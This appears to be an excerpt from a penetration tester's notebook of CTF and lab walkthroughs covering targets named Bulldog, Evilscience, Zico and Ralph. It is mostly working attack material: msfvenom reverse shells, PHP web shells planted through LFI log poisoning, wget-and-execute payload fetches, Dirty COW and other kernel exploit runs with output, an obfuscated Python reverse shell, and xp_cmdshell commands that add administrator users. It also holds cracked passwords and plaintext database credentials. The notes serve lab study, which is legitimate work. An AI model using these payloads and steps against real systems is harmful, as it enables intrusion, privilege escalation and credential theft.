    *c6f7e34d5d08ba4a40dd5627508ccb55b425e279
    *0e6ae9fe8af1cd4192865ac97ebf6bda414218a9
    *553d917a396414ab99785694afd51df3a8a8a3e0
    *ddf45997a7e18a25ad5f5cf222da64814dd060d5
    *d8b8dd5e7f000b8dea26ef8428caf38c04466b3e


    ddf45997a7e18a25ad5f5cf222da64814dd060d5 SHA1 : bulldog
    d8b8dd5e7f000b8dea26ef8428caf38c04466b3e SHA1 : bulldoglover

    The useranme nick and the passwor bulldog was used to login

## Page 125

Recevied a limited web-shell which it was vulnerable to RCE, meaning you can run multiple
    commands at once:

    Ls && wget -O shell.py http://192.168.73.169/monster/shell_reverse.py


    Execute the shell

    GCC is not installed and icannot get the scripts to compile i need to try dirty cow the few different ones to
    see if it will work


    So i hacked it by looking at the /etc/cron.d/<something>
    The cron.d jobs should be checked so it doesn't show any full permissions services that are ".py"
    as this was the most popular type of environment.

    So the overall aim was to get a service or a job that is executed as root... Then try to inject it so it
    can run what ever you want as ROOT.

    //the cron.d job




   What this translates to is “As root, run AVApplication.py every minute”. The /1 specifies to run every minute (without the
    slash it would run during the first minute of every hour).



    Basically i created a meterpreter python reverse shell and copied the content of it and pasted it t
    to the .avapplication.py script
    This is python because our cron.d job is running ".avapplication.py" everyone min as root.

    //creating the reverse shell python via the metrepreter


    msfvenom -p cmd/unix/reverse_python LHOST=192.168.56.101 LPORT=6000 -f raw > reverse.py

    Check this out :
    Reverse shell

## Page 126

So we need to then copy the content of reverse.py to the "AVApplication.py" this is easily done
    by
   Copying it over to the vicitims machine from ours
   cat reverse.py > /.hiddenAVDirectory/AVApplication.py
   Then it setup your listener and listen for it, but basically finding that service that run as full ROOT
    is the difficult part.

    Next things :
    take a look at the report ran by pentest money auditing see what happened there. Was it
    picked up ?

    Learn about Cron.d jobs


    //Source
    https://warhable.wordpress.com/2017/11/08/ctf-bulldog/




Notes to consider when Hacking
Tuesday, November 28, 2017
4:56 PM


This is a topic to help me see the hints and events that occur during hacking and trying to use them
to hack:

The main goal after getting shell is to see what I can do to escalate my priv, this can be done by
getting a Shell back to our again BUT THIS TIME BY A ROOT, yes a root user, but putting it in a cron.b
job or script like cgi so when it runs the script it will be a root calling back. Remember after your
findings always go back to the start and see the services that are running and how we started off
from… if SMB is open check for a folder that is being shared that is using SMB.

Look at the cron.d jobs which are like window task schedulers, that are ran by full root or
administrator permission.
How to setup a proper cron.d job properly without root user :
 http://blog.tobiasforkel.de/en/2015/03/19/setup-cron-job-for-apache-user/



 echo "<?php system(\$_GET['cmd']); ?>" > exploit.php               this can be injected into
                                                                    a text box, comment box
                                                                    or a file upload box.
 SSH '<?php echo system($_GET['c']);?>'@192.168.199.131              this will write a GET
                                                                    command and register it
                                                                    as a "c" within the
                                                                    "auth.log"

## Page 127

Then we can browse to it by doing the bellow :

Basically when we upload the php code it just spawns open a CMD line , so we need to just
browse to it.

www.example.com/ftp/exploit.php?cmd=whoami

So we can use one liner WEB SHEll but having an "evil.php" that contains either of the below
code :

<?php system($_GET['cmd']); ?>

<?php passthru($_REQUEST['cmd']); ?>


Then run the "evil.php" within the URL that by calling it and also include the "cmd" as this will make
sure the parmeter "cmd" is called.

USE CURL OR WEBSITE ( both GET calls)

curl http://192.168.56.101/evil.php?cmd=ifconfig




Check the server :
/var/www/
/var/log
Cgi-admin/pages



Af
Dirty cow :

http://kb.odin.com/en/129682




Evilscience
Tuesday, December 5, 2017
8:24 PM


The host was scanned and only two ports were open 80 and 22

After browsing the website I have noticed there is ODD pages displayed as
such.

## Page 128

http://192.168.199.131/index.php?file=about.php

Using standard fuzzing and DIRB have displayed nothing, therefore it got me
thinking that we need a good LFI/RFI wordlist that can try different
combinations to see if you get any results .


root@kali:~/new-lab# dirb http://192.168.199.131/index.php?file=
/usr/share/seclists/Fuzzing/JHADDIX_LFI.txt
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Dec 5 15:15:21 2017
URL_BASE: http://192.168.199.131/index.php?file=
WORDLIST_FILES: /usr/share/seclists/Fuzzing/JHADDIX_LFI.txt

-----------------

GENERATED WORDS: 861

---- Scanning URL: http://192.168.199.131/index.php?file= ----
+ http://192.168.199.131/index.php?file=/var/log/auth.log (CODE:302|SIZE:10536)
+ http://192.168.199.131/index.php?file=/var/log/lastlog (CODE:200|SIZE:590633)
+ http://192.168.199.131/index.php?file=/var/run/utmp (CODE:200|SIZE:8353)

Li4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vLi4vZXRjL3NoYWRvdyUwM
-----------------
END_TIME: Tue Dec 5 15:15:22 2017
DOWNLOADED: 861 - FOUND: 3

//THE LFI.txt is on the /root/desktop



Then using CURL we managed to pull each website down and looked at the context of it.

## Page 129

OS is currently on 4.10.0- and is up to date no exploit .



The command to type multiple commands together :

 curl 192.168.199.131/index.php?file=/var/log/auth.log|uname   This will execute the uname

NEED TO FIND OUT WHY IT DISPLAYS MY MACHINE INSTEAD OF THE TARGET!
Answer : because we weren't calling any GET function and were just piping the command and
typing another thing on it.

## Page 130

We can inject A GET function command in the auth.log by the use of SSH this is
for PHP injection only!

We use the SSH as we know the LFI provides us the ability to check the
auth.log which stores all SSH connections.

The injection we used is :

ssh "<?php echo system($_GET['cmd']);?>"@192.168.199.131


The above command will run from the GET variable. The “system” call from
PHP is what does the actual executing.

Basically the $_GET[‘cmd’] just takes the argument i pass it (in the cmd
variable), and gives it to “system” to execute it. In reality you can name the
variable whatever you’d like. If you called your variable “foo”, it would look like
this.

## Page 131

http://x.x.x.x/index.php?file=%2fvar%2flog%2fauth.log&foo=cat%20/etc/pass
wd

The use of %20 will ensure the script is not reading the space


//When LFI works

//works
curl 'http://192.168.199.131/index.php?file=/var/log/auth.log&cmd=pwd;ls'


The issue with the above was missing the " ' "

//now we can processed with the below web delivery attack method

//WE use "web_delivery "exploit. This will open a listener on our machine and
it will require the use to connect back to us, once we run the exploit it will
state that the victim requires to run the below ( this can vari depending on the
payload used)
This only works if you have a way of executing commands via the victims
machine like a CMD or SHELL

## Page 132

So now we have LFI that uses "cmd" to execute commands on the victims
machine.. So we can run the below to get the machine connecting to the
metasploit
At the start it is ' ' ' at the end is " ' ' '

>>> import requests

## Page 133

>>> url = '''http://192.168.199.131/index.php?file=/var/log/auth.log&cmd=php
-d allow_url_fopen=true -r
"eval(file_get_contents('http://192.168.199.132:8082/kYY7p5G'));"'''
>>> resp = requests.get(url)




Zico
Monday, December 25, 2017
8:26 PM


LFI:

The use of the LFI proc brute force

So I used the proc-lfi on the desktop to brute force it

The results were as shown below

The status show the PID as well as the FD size which lets us know how many
link we might have to enumerate before find the logs

## Page 134

//apache config file
Look at the error config part if its
http://192.168.199.133/view.php?page=/../../../../../../../../../../etc/apache2/apache2.conf

If the below exist then look at the "envvars"

ErrorLog: The location of the error log file.
# If you do not specify an ErrorLog directive within a <VirtualHost>
# container, error messages relating to that virtual host will be
# logged here. If you *do* define an error logfile for a <VirtualHost>
# container, that host's errors will be logged there and not here.
#
ErrorLog ${APACHE_LOG_DIR}/error.log


http://192.168.199.133/view.php?page=/../../../../../../../../../../etc/apache2/envvars


# Since there is no sane way to get the parsed apache2 config in scripts, some
# settings are defined via environment variables and then used in apache2ctl,
# /etc/init.d/apache2, /etc/logrotate.d/apache2, etc.
export APACHE_RUN_USER=www-data
export APACHE_RUN_GROUP=www-data
export APACHE_PID_FILE=/var/run/apache2$SUFFIX.pid
export APACHE_RUN_DIR=/var/run/apache2$SUFFIX
export APACHE_LOCK_DIR=/var/lock/apache2$SUFFIX
# Only /var/log/apache2 is handled by /etc/logrotate.d/apache2.
export APACHE_LOG_DIR=/var/log/apache2$SUFFIX

We can see in this line, that the "APACHE_LOG_DIR" variable is set to the directory
"/var/log/apache2". This means that when combined with the directive in the "apache2.conf" file,
Apache will log into a file called "/var/log/apache2/error.log":

sudo ls /var/log/apache2
access.log error.log other_vhosts_access.log

## Page 135

No luck with the log file.

We process with the login of phpliteadmin v1.9.3 which logged in with the use of

Password : admin

Trying to maniple it so I can execute malicious code.
Looking through the database I have came across the below

zico
96781a607f4e9f5f423ac01f0dab0ebd MD5 : zico2215@

root
653f4b285089453fe00e2aafac573414 MD5 : 34kroot34



So the phpliteadmin v1.9.3 is vulnerable to remote PHP code injection
https://www.exploit-db.com/exploits/24044/

This issue was exploit by the follow steps:

  1.   Admin password login
  2.   Create a DB named hack.php
  3.   Then created a table called "behnam"
  4.   Within the table I created a text entry

## Page 136

The code inserted is " <?php phpinfo()?>
This will display all of the configuration of the php file.. So we can do the below :

  5. To run this we need to first run this in our LFI that we have found :

But the path might be different so click on the database.php then look at the structure tab

http://192.168.199.133/view.php?page=/../../../../../../../../../../usr/databases/hack.php

So the location is advertised on the PHP page



But the path might be different so click on the database.php then look at the structure tab

## Page 137

So we know that the injection of the <?php phpinfo()?> worked so we can inject anything there such
as : <? Php system("whoami");?>


So then we inserted the below steps

//two steps broken down

<?php system("wget http://192.168.199.132/monster/shell_1234-new -O /tmp/shell_1234-
new");?>

<?php system("chmod +x /tmp/shell_1234-new; /tmp/shell_1234-new");?>

Doing one massive line does not work

So we then got a shell back and we started to look around . In the /home/zico/wordpress/wp-
config.php we found the password without any hashing or crypto

So we tired ssh with the zinco credentials and worked


Running "sudo -l" gives us the files that are root and we can access as well as the user ZICO

So once we are in the machine we do some basic enurmation and find out that the machine is
currently running :

zico@zico:/tmp$ uname -a
Linux zico 3.2.0-23-generic #36-Ubuntu SMP Tue Apr 10 20:39:51 UTC 2012
x86_64 x86_64 x86_64 GNU/Linux

zico@zico:/tmp$ lsb_release -a

## Page 138

No LSB modules are available.
Distributor ID:     Ubuntu
Description:     Ubuntu 12.04.5 LTS
Release:      12.04
Codename:        precise
zico@zico:/tmp$


Which is vulnerable to dirty cow exploit ID = 40839 . This exploit is covers
from Linux kernal 2.6.22 till 3.9 so as the machine supports GCC we just
downloaded it complied it and ran it and we got root:



zico@zico:/tmp$ wget http://192.168.199.132/monster/40839.c
--2018-01-07 03:54:30-- http://192.168.199.132/monster/40839.c
Connecting to 192.168.199.132:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 5006 (4.9K) [text/x-csrc]
Saving to: `40839.c'

100%[========================================================>]
5,006   --.-K/s in 0s

2018-01-07 03:54:30 (381 MB/s) - `40839.c' saved [5006/5006]

zico@zico:/tmp$ ls -l
total 220
-rw-rw-r-- 1 zico zico 4705 Jan 8 2018 26131.c
-rwxr-xr-x 1 www-data www-data 3664 Jan 6 21:46 33589.c
-rw-rw-r-- 1 zico zico 3664 Jan 6 21:46 33589.c.1
-rw-rw-r-- 1 zico zico 5119 Jan 7 00:34 37292.c
-rw-rw-r-- 1 zico zico 5006 Jan 27 2018 40839.c
-rwxr-xr-x 1 www-data www-data 13235 Jan 6 21:20 exploit
-rw-rw-r-- 1 zico zico   0 Jan 7 03:10 exploit1
-rw-r--r-- 1 root root 4055 Jan 7 03:21 exploit.zip
-rwxrwxr-x 1 zico zico 13235 Jan 7 02:45 fuckoff
drwxrwxr-x 2 zico zico 4096 Jan 7 03:09 hi
-rwxrwxr-x 1 zico zico 13887 Jan 7 03:40 hihi
-rwxrwxr-x 1 zico zico 13887 Jan 7 02:56 lasttime
-rw-rw-r-- 1 zico zico   1 Jan 7 02:49 night

## Page 139

-rwxrwxr-x 1 zico zico 13510 Jan 7 00:35 ofs
-rw-r--r-- 1 www-data www-data 1683 Jan 6 21:32 removeroot.php
-rwxrwxr-x 1 zico zico 13235 Jan 7 02:34 root
-rwxrwxr-x 1 zico zico 13235 Jan 7 03:32 rootme
-rwxrwxrwx 1 zico zico 12188 Jan 8 2018 rootme.1
-rwxrwxr-x 1 zico zico 13235 Jan 7 03:33 rootyou
-rwxr-xr-x 1 www-data www-data 183 Jan 6 15:37 shell_1234-new
drwxrwxr-x 2 zico zico 4096 Jan 7 03:19 tmp
-rwxrwxrwx 1 zico zico 12188 Jan 27 2018 vnik
-rwxrwxrwx 1 zico zico 12156 Jan 27 2018 vnik1
zico@zico:/tmp$ gcc -pthread 40839.c -o dirty -lcrypt
zico@zico:/tmp$ ls -l
total 236

*******************************

zico@zico:/tmp$ ./dirty
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password:
Complete line:
firefart:fiWYyw5oIBB.2:0:0:pwned:/root:/bin/bash

mmap: 7f33f2b85000
madvise 0

ptrace 0
Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'firefart' and the password 'behnam'.


DON'T FORGET TO RESTORE! $ mv /tmp/passwd.bak /etc/passwd
Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'firefart' and the password 'behnam'.

zico@zico:/tmp$
DON'T FORGET TO RESTORE! $ mv /tmp/passwd.bak /etc/passwd

*****************************************

I just SSH firefar@192.168.199.133 -p behnam

## Page 140

Another option is the use of exploit "26131c"

From <https://www.exploit-db.com/exploits/26131/>


Which is also vulnerable to such attack
******************************************

zico@zico:/tmp$ gcc 26131.c -o hihi
gcc 26131.c -o hihi

zico@zico:/tmp$ ./hihi
./hihi
Searchin...
detected CONFIG_JUMP_LABEL
perf_swevent_enabled is at 0xffffffff81ef67e0
IDT at 0xffffffff81dd7000
Using interrupt 0
Shellcode at 0x81000000
Triggering sploit
Got signal
Launching shell
# ls



Check this

https://tools.kali.org/exploitation-tools/linux-exploit-suggester

https://www.exploit-db.com/exploits/26131/

Find out how we found that and what I need to do




/phpinfo.php

## Page 141

Exploit list
07 January 2018
03:55


 lsb_release -a                              To show the OS and release

 Check out https://www.exploit-              very good for OS on 3.2.0-23 3.13.0 < 3.19
 db.com/exploits/37292/                      Ubuntu 12.04/14.04/14.10/15.04

 Works make sure you follow the exact name   Linux simple 3.16.0-30-generic #40~14.04.1-
 ofs                                         Ubuntu SMP Thu Jan 15 17:45:15 UTC 2015 i686
                                             i686 I

                                             Distributor ID:     Ubuntu
                                             Description:      Ubuntu 14.04.2 LTS
                                             Release:      14.04
                                             Codename:        trusty
                                             #




// find the list of uid
find / -perm -u=s -type f 2>/dev/null
Check the version of nmap

## Page 142

exploit
Sunday, January 28, 2018
9:16 PM




So the exploit for the "userpro" plugin exist by the use of exploit 43117

POC:

1 - Google Dork inurl:/plugins/userpro

2 - Browse to a site that has the userpro plugin installed.

3 - Append ? up_auto_log=true to the target:
http://www.targetsite.com/?up_auto_log=true

4 - If the site has a default 'admin' user you will now see the wp menu at the
top of the site. You are now logged in
will full administrator access.




The apache server 2.3 to 2.5

roduct: Apache HTTP Server mod_session_crypto
Affected Versions: 2.3 to 2.5
Fixed Versions: 2.4.25
Vulnerability Type: Padding Oracle
Security Risk: high
Vendor URL: https://httpd.apache.org/docs/trunk/mod/mod_session_crypto.html
Vendor Status: fixed version released
Advisory URL: https://www.redteam-pentesting.de/advisories/rt-sa-2016-001.txt
Advisory Status: published
CVE: CVE-2016-0736
CVE URL: https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2016-0736



From <https://www.exploit-db.com/exploits/40961/>




The list of effected servers :

## Page 143

http://qmmf.com/wp-content/plugins/userpro-rating/admin/




Word press HACK

Use the wpscan , then point it to the website that wordpress is installed in use
the flag --enumerate vp or u

The /readme.html exposes the version of wordpress




10.11.1.31
29 March 2018
00:35



dir "C:\Inetpub\AdminScripts"

echo test > test.txt


10.11.131 & type "C:\Program Files\freeSSHd\FreeSSHDService.ini"

2013 08:42 AM
.
01/02/2013 08:42 AM
..
09/26/2008 08:26 AM 668 DSAKey.cfg
09/26/2008 08:29 AM 1,107 FreeSSHDService.ini
09/26/2008 08:28 AM 395 root
09/26/2008 08:26 AM 887 RSAKey.cfg
4 File(s) 3,057 bytes
2 Dir(s) 1,878,183,936 bytes free


C:\Program Files\freeSSHd\root" ************8

## Page 144

ssh-rsa
AAAAB3NzaC1yc2EAAAABIwAAAQEAzx6C2kxbb2qPx9eRyW072CYpMhpa2zAlzgdBcElRS49cvTJlDcjqv
C8DlpZL9FplzcfpCmD2xisb0VdHUtG2iteYQG5WaxUEeHd4t9XRqA9zCU3QjKq4jIDoT1A54HYLoEBk/jTx
jUbaczfoFSgcZEOivBIZEM6usJW4gDgbpok1UoxHfmn7rRs43rgBKxKMpFZyp0+MsDlvKMZUie6F0mY60
E2YSlwoyLAJKi0q1/oWB5Kmd3YtP20LIsVqvmbX7zcMXwXgztff0Wxj1dps0x6i1StYx1l14sU84comlceyZj
zeYpqMoL+4OtWt4goqTqpiQasnXfv2vhNvCQXQaQ== root@explorer


Pinging 10.11.0.131 with 32 bytes of data:

Reply from 10.11.0.131: bytes=32 time=51ms TTL=64
Reply from 10.11.0.131: bytes=32 time=52ms TTL=64
Reply from 10.11.0.131: bytes=32 time=55ms TTL=64
Reply from 10.11.0.131: bytes=32 time=52ms TTL=64

Ping statistics for 10.11.0.131:
Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
Minimum = 51ms, Maximum = 55ms, Average = 52ms
[Telnet server]
TelnetListenAddress=0.0.0.0
TelnetListenPort=23
TelnetMaxConnections=0
TelnetTimeout=0
TelnetBanner=
TelnetCMD=C:\WINDOWS\system32\cmd.exe
TelnetRun=0
TelnetNewConsole=1
[SSH server]
SSHListenAddress=0.0.0.0
SSHListenPort=60000
SSHMaxConnections=0
SSHTimeout=0
SSHBanner=
SSHCMD=C:\WINDOWS\system32\cmd.exe
SSHRun=1
SSHNewConsole=1
SSHCiphers=0
SSHMACs=65535
SSHPasswordAuth=1
SSHPublickeyAuth=0
SSHPublickeyPath=C:\Program Files\freeSSHd\
RSAKeyPath=C:\Program Files\freeSSHd\RSAKey.cfg
DSAKeyPath=C:\Program Files\freeSSHd\DSAKey.cfg
[SSH tunneling]
SSHLocalTunnel=1
SSHLocalTunnelOnly=0
SSHRemoteTunnel=1
SSHRemoteTunnelOnly=0
[SFTP]
SFTPHomePath=c:\

## Page 145

[Access filtering]
HostRestrictions=
HostRestrictionsAllow=0
[Logging]
LogEvents=0
LogFilePath=C:\Program Files\freeSSHd\freesshd.log
LogResolveIP=0
[Automatic updates]
UpdateCheckOnStartup=0
UpdateDontPrompt=0
UpdateShowMessages=1
UpdateLastMessageID=0
[Users]
UserCount=1
[User0]
Name=root
Auth=2
Password=DC76E9F0C0006E8F919E0C515C66DBBA3982F78502
Domain=
Shell=1
SFTP=1
Tunnel=1




Pinging 10.11.0.131 with 32 bytes of data:

Reply from 10.11.0.131: bytes=32 time=134ms TTL=64
Reply from 10.11.0.131: bytes=32 time=106ms TTL=64
Reply from 10.11.0.131: bytes=32 time=107ms TTL=64
Reply from 10.11.0.131: bytes=32 time=107ms TTL=64

Ping statistics for 10.11.0.131:
Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
Minimum = 106ms, Maximum = 134ms, Average = 113ms
Volume in drive C has no label.
Volume Serial Number is 9C2A-2808

Directory of C:\

02/17/2008 07:35 PM 0 AUTOEXEC.BAT
02/17/2008 07:35 PM 0 CONFIG.SYS
02/17/2008 08:25 PM
Documents and Settings
02/18/2008 08:23 AM
FPSE_search
02/18/2008 08:24 AM
Inetpub
02/26/2008 08:16 PM

## Page 146

Logs
02/13/1999 07:02 PM 39,184 Ntrights.exe
11/08/2014 08:56 PM
Program Files
02/09/2010 05:34 AM
Python26
07/09/2004 02:15 AM 2,438,830 setupssh.exe
04/20/2016 11:16 PM
WINDOWS
02/17/2008 07:36 PM
wmpub
4 File(s) 2,478,014 bytes
8 Dir(s) 1,872,130,048 bytes free




net "user behnam /add"




25/2008 12:32 PM
..
02/25/2008 12:33 PM
80
02/25/2008 12:58 PM
MSSQL
0 File(s) 0 bytes
4 Dir(s) 1,878,183,936 bytes free




new one


52.56.37.236 - set




ssh ec2-user@35.178.122.216 -i key1.pem --Ubuntu -set




yum update -y && yum install python-pexpect python-crypto python-openssl python-pefile

## Page 147

msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=35.178.122.216 LPORT=21 -f elf > shell.sh




use exploit/multi/handler




payload linux/x64/meterpreter/reverse_tcp




msfvenom -p cmd/unix/reverse_python LHOST=172.31.18.196 LPORT=443 -f raw > shell.py




notes :


dir c:\Python26z\python.exe




Python26




Pinging 10.11.1.31 with 32 bytes of data:


Reply from 10.11.1.31: bytes=32 time<1ms TTL=128
Reply from 10.11.1.31: bytes=32 time<1ms TTL=128
Reply from 10.11.1.31: bytes=32 time<1ms TTL=128
Reply from 10.11.1.31: bytes=32 time<1ms TTL=128


Ping statistics for 10.11.1.31:
Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
Minimum = 0ms, Maximum = 0ms, Average = 0ms
Volume in drive C has no label.
Volume Serial Number is 9C2A-2808

## Page 148

Directory of c:\Program Files


11/08/2014 08:56 PM
.
11/08/2014 08:56 PM
..
11/08/2014 08:56 PM
Adobe
02/27/2015 07:47 PM
Common Files
02/17/2008 07:30 PM
ComPlus Applications
02/18/2008 10:35 AM
Debugging Tools for Windows
01/02/2013 08:42 AM
freeSSHd
02/17/2008 07:32 PM
Internet Explorer
02/25/2008 12:32 PM
Microsoft SQL Server
02/17/2008 07:31 PM
NetMeeting
02/17/2008 07:32 PM
Online Services
02/17/2008 07:32 PM
Outlook Express
02/18/2008 08:18 AM
VMware
02/17/2008 07:35 PM
Windows Media Player
02/17/2008 07:29 PM
Windows NT
0 File(s) 0 bytes
15 Dir(s) 1,860,435,968 bytes free

## Page 149

in the main root




Ntrights.exe




um = 0ms, Maximum = 0ms, Average = 0ms
<br>
Volume in drive C has no label.
<br>
Volume Serial Number is 9C2A-2808
<br>


<br>
Directory of C:\
<br>


<br>
02/17/2008 07:35 PM               0 AUTOEXEC.BAT
<br>
02/17/2008 07:35 PM               0 CONFIG.SYS
<br>
02/17/2008 08:25 PM <DIR>            Documents and Settings
<br>
02/18/2008 08:23 AM <DIR>            FPSE_search
<br>
02/18/2008 08:24 AM <DIR>            Inetpub
<br>
02/26/2008 08:16 PM <DIR>            Logs
<br>
02/13/1999 07:02 PM          39,184 Ntrights.exe
<br>
11/08/2014 08:56 PM <DIR>            Program Files
<br>
02/09/2010 05:34 AM <DIR>            Python26
<br>
07/09/2004 02:15 AM        2,438,830 setupssh.exe
<br>

## Page 150

04/20/2016 11:16 PM <DIR>               WINDOWS
<br>
02/17/2008 07:36 PM <DIR>               wmpub
<br>
          4 File(s)   2,478,014 bytes
<br>
          8 Dir(s) 1,860,423,680 bytes free
<br>




10.11.1.31 & C:\Python26\python.exe "-h"




10.11.1.31 & xcopy "exploit.py C:\Python26"




Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
Minimum = 0ms, Maximum = 0ms, Average = 0ms
Volume in drive C has no label.
Volume Serial Number is 9C2A-2808


Directory of C:\Python26


03/29/2018 09:44 AM
.
03/29/2018 09:44 AM
..
03/29/2018 09:44 AM 221 be.py
02/09/2010 05:34 AM
DLLs
02/09/2010 05:34 AM
Doc
02/09/2010 05:34 AM
include
02/09/2010 06:46 AM

## Page 151

Lib
02/09/2010 05:34 AM
libs
10/26/2009 08:32 AM 39,769 LICENSE.txt
10/26/2009 06:59 AM 152,261 NEWS.txt
10/26/2009 08:25 AM 26,624 python.exe
10/26/2009 08:27 AM 27,136 pythonw.exe
10/26/2009 06:59 AM 56,189 README.txt
02/09/2010 05:34 AM
tcl
02/09/2010 05:34 AM
Tools
10/26/2009 08:23 AM 49,664 w9xpopen.exe
7 File(s) 351,864 bytes
9 Dir(s) 1,860,354,048 bytes fr




C:\Python26\be.py
Commands to run :

C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)),
[[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(),
__ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except',
(), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback:
__exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in
[((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None,
'__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda
__after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for
__g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in
[(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in
[(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE,
stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in
[(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in
[(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda:
(__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'],
__l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l:
[(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']),
__after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in
[(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}),
's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket',
__g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading']
in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))),
globals(), __import__('contextlib'))"

## Page 152

Check all the programfiles installed files, try to get a FTP and maybe it would work.


Check the firewall

Smbclient : smbclient //10.11.1.31/wwwroot -I 10.11.1.31 -N




Step by step of Ralpeh
30 March 2018
18:06


Ran NMAP got the list of ports then used NIKTO and dirb to get a list of
directories and tried the _VTI_

The use of the num4linux. Nmap smb showed that there was a smb
anonymous login

//smb commands
//To connect
smbclient //10.11.1.31/wwwroot -I 10.11.1.31 -N


//To list the shares on smb


smbclient -L //10.11.1.31/wwwroot -I 10.11.1.31 -N



//non interactive shell to interactive …

Using the "ping.py" I got a shell via browsing to my smbserver that I started

http://10.11.1.31/_vti_pingit/pingit.html

 so started a smbserver on my machine then put the meterpeter shell.exe on
the smb server folder and then connected to it via the windows machine

## Page 153

//windows smb to get the shell.exe . This works because when SMB is enabled
windows will connect to any SMB share as it is local so "\\IP\shell.exe --no-pass
"" this will run it without any issues and connect to it without any pass


10.11.1.31 & \\10.11.0.198\ROPNOP\shell.exe --no-pass


**started a listener on my machine on port 4444*


Once got a shell back to my machine I managed to look better and found the
log-off.asp.txt file
checked the login-off.asp.txt and managed to get the password and username
of the server
Within the /wwwroot/login-off.asp.txt
//username and password found
meterpreter > cat login-off.asp.txt
<%


function stripFilter(strWords)


stripFilter = replace(strWords, "'", "")
stripFilter = replace(stripFilter, "-", "")
stripFilter = replace(stripFilter, "&", "")
stripFilter = replace(stripFilter, "%", "")
stripFilter = replace(stripFilter, "\", "")
stripFilter = replace(stripFilter, "/", "")
stripFilter = replace(stripFilter, "|", "")
stripFilter = replace(stripFilter, ">", "")


end function


set cnn = server.createobject("ADODB.Connection")

## Page 154

cnn.open "PROVIDER=SQLOLEDB;DATA SOURCE=RALPH; User ID=sa
;PWD=poiuytrewq; DATABASE=bankdb"


myUsrName = stripFilter(request.form("txtLoginID"))
myUsrPassword = stripFilter(request.form("txtPassword"))


sSql = "SELECT * FROM tblCustomers where cust_name='" & myUsrName & "'
and cust_password='"&myUsrPassword&"'"


Set rs = Server.CreateObject("ADODB.Recordset")
rs.Open sSql, cnn, 3, 3


if rs.BOF or rs.EOF then
  Response.write "<html><title>Offensive ASP Test Page</title>"
  response.write "<br><br><center><h1>ACCESS DENIED</h1></center>" %>
  <meta http-equiv="REFRESH"content="2;url=base-login.asp"><%
else
  Response.write "Login OK"
  Response.write "<html><title>Offensive ASP Example</title>" %>
  <meta http-equiv="REFRESH" content="0;url=restricted.htm"><%


End If


rs.Close
cnn.Close


set rs = nothing
set cmd = nothing
set cnn = nothing


%>

## Page 155

Then used the username and password along with the NMAP script exploit for
server 2000 to connect to the DB and because the xp-cmdshell was enabled we
can excute commands, for next time make sure you check it via the metaspolit
to see if xp_cmd is enabled :)




Then used RDP to connect to it

## Page 156

proof ; 26b4cb0930a3e3be4da8e9d738607427



Note to behnam:

Do not give up! Remember this!! See you had to enumerate everything!! Then
have a look at the services installed, look what services it has and open the
same on your machine and connect to it get a ".exe" think of that behnam.


NMAP commands :

## Page 157

nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net localgroup administrators behnam /add" 10.11.1.31


nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net user" 10.11.1.31


# nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net user behnam rooter /ADD" 10.11.1.31



To add user : net user behnam password1 /ADD
To add behnam to admin : net localgroup administrators behnam /add

The ftp.exe is in : C:\Windows\system32\ftp.exe



pain
02 April 2018
01:03


PAIN machine




<?php


// Show all information, defaults to INFO_ALL
phpinfo();


?>


The machine fails to get the reverse shell working,

Start a python web server on the machine and retrive files from there.
Target 10.11.1.35

## Page 158

Dirb found a directory https://10.11.1.35/sections.php?page=

then i used that with the uniscan LFI to exploit any LFIs


